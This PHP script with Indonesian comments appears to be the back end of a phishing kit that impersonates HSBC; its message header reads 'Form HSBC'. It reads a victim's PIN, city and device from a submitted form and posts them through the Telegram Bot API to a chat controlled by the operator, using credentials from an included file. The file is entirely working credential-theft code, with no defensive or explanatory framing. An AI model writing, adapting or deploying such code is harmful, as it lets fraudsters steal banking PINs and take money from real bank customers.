<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php";
// Ambil data dari request
$data = json_decode(file_get_contents("php://input"), true);

// Ambil detail data
$pin     = htmlspecialchars($data['pin'] ?? '');
$kota    = htmlspecialchars($data['city'] ?? '');

$device  = htmlspecialchars($data['device'] ?? '');


// Format pesan ke Telegram
$pesan = "꧁•⊹٭𝑭𝒐𝒓𝒎 𝑯𝑺𝑩𝑪٭⊹•꧂\n\n";
$pesan .= "*PIN:* `$pin`\n\n";
$pesan .= "*Kota:* $kota\n";
$pesan .= "*Perangkat:* $device\n";


// Kirim ke Telegram
$url = "https://api.telegram.org/bot$id_bot/sendMessage";
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode([
    'chat_id' => $telegram_id,
    'text' => $pesan,
    'parse_mode' => 'Markdown'
]));

$response = curl_exec($ch);
curl_close($ch);

// Tanggapan jika dibutuhkan
echo json_encode(['status' => 'ok', 'response' => $response]);